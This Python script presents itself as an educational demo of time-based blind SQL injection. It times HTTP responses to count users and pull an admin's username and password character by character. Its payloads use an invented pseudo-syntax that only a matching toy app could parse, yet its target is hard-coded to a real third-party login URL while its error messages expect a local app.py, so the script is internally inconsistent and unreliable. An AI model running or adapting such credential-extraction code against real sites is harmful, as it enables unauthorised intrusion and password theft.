"""
=============================================================
  TIME-BASED BLIND SQL INJECTION - ATTACK DEMO
  FOR EDUCATIONAL PURPOSES ONLY
=============================================================

  HOW IT WORKS:
  The attacker sends a specially crafted username to /search.
  The payload embeds a YES/NO question (condition) + a delay trigger.
  The server delays its response ONLY if the condition is TRUE.

  Attacker measures response time:
    > 2 seconds = TRUE  ✓
    < 0.5 seconds = FALSE ✗

  This way, data is extracted ONE CHARACTER AT A TIME
  with ZERO visible output from the database!
=============================================================
"""

import requests
import time
import string
import sys

TARGET          = "https://tryhackme.com/login"
DELAY_SECONDS   = 2      # server sleeps this long if condition TRUE
DELAY_THRESHOLD = 1.5    # if response > this → TRUE
CHARSET         = string.ascii_letters + string.digits + "_@!#$%"

G  = "\033[92m"
R  = "\033[91m"
Y  = "\033[93m"
C  = "\033[96m"
W  = "\033[97m"
D  = "\033[2m"
RS = "\033[0m"


def banner():
    print(f"""
{R}╔══════════════════════════════════════════════════════════╗
║      TIME-BASED BLIND SQL INJECTION DEMO                 ║
║      Target : {TARGET:<43}║
║      ⚠  Educational Use Only                             ║
╚══════════════════════════════════════════════════════════╝{RS}
""")


def inject(condition_code: str) -> bool:
    """
    Sends payload to /search with an embedded condition.
    Returns True if server response was slow (condition = TRUE).

    Payload format:
      IF_COND_<condition>_ENDCOND IF_TRUE_DELAY_<seconds>
    The vulnerable app parses this and sleeps if condition is true.
    """
    payload = f"IF_COND_{condition_code}_ENDCOND IF_TRUE_DELAY_{DELAY_SECONDS}"
    params  = {"username": payload}

    try:
        start   = time.time()
        requests.get(TARGET, params=params, timeout=15)
        elapsed = time.time() - start
    except requests.exceptions.RequestException:
        print(f"\n{R}[!] Cannot reach {TARGET}")
        print(f"[!] Make sure app.py is running first!{RS}")
        sys.exit(1)

    print(f"  {D}({elapsed:.2f}s){RS}", end="")
    return elapsed > DELAY_THRESHOLD


def get_user_count() -> int:
    print(f"\n{C}[STEP 1] Counting users in the database...{RS}")
    for n in range(1, 15):
        print(f"  Testing count = {n} ...", end=" ", flush=True)
        if inject(f"COUNT_EQ_{n}"):
            print(f" {G}✓ TRUE — there are {n} users!{RS}")
            return n
        else:
            print(f" {R}✗ false{RS}")
    return -1


def extract_string(table: str, col: str, where_col: str, where_val: str, label: str, max_len: int = 20) -> str:
    print(f"\n{C}[STEP] Extracting {label}...{RS}")
    result = ""

    for pos in range(1, max_len + 1):
        found = False
        for char in CHARSET:
            # condition code: CHAR_users_password_username_admin_POS_1_IS_S
            cond = f"CHAR_{table}_{col}_{where_col}_{where_val}_POS_{pos}_IS_{char}"
            print(f"  pos={pos} char='{char}'", end="", flush=True)

            if inject(cond):
                result += char
                print(f" {G}✓  →  {W}{result}{RS}")
                found = True
                break
            else:
                print(f" {R}✗{RS}")

        if not found:
            print(f"  {D}(end of string at position {pos}){RS}")
            break

    print(f"\n{G}  ✓ Extracted {label}: {W}{result}{RS}")
    return result


def main():
    banner()

    print(f"""{Y}HOW IT WORKS:
  The app has a vulnerable /search endpoint.
  We send a payload with a YES/NO condition embedded.
  If condition is TRUE → server sleeps {DELAY_SECONDS}s → slow response
  If condition is FALSE → instant response

  Response > {DELAY_THRESHOLD}s = TRUE ✓
  Response < {DELAY_THRESHOLD}s = FALSE ✗

  We ask questions like:
    "Is the 1st char of admin's password 'S'?"
  And read the answer from the response TIME alone!
{RS}""")

    input(f"{W}  Press ENTER to start the attack...{RS}\n")

    # Step 1: Count users
    count = get_user_count()
    if count == -1:
        print(f"{R}[!] Could not count users. Is app.py running?{RS}")
        return

    # Step 2: Extract admin username
    admin_user = extract_string(
        table="users", col="username",
        where_col="role", where_val="admin",
        label="admin username"
    )

    # Step 3: Extract admin password
    admin_pass = extract_string(
        table="users", col="password",
        where_col="username", where_val=admin_user,
        label="admin password"
    )

    # Final summary
    print(f"""
{R}╔══════════════════════════════════════════════════════╗
║              ATTACK RESULTS                          ║
╠══════════════════════════════════════════════════════╣
║  Users found  : {str(count):<37}║
║  Admin user   : {admin_user:<37}║
║  Admin pass   : {admin_pass:<37}║
╠══════════════════════════════════════════════════════╣
║  ✓ Extracted with ZERO visible output from DB        ║
║  ✓ Only HTTP response TIMING was used                ║
╚══════════════════════════════════════════════════════╝{RS}
""")


if __name__ == "__main__":
    main()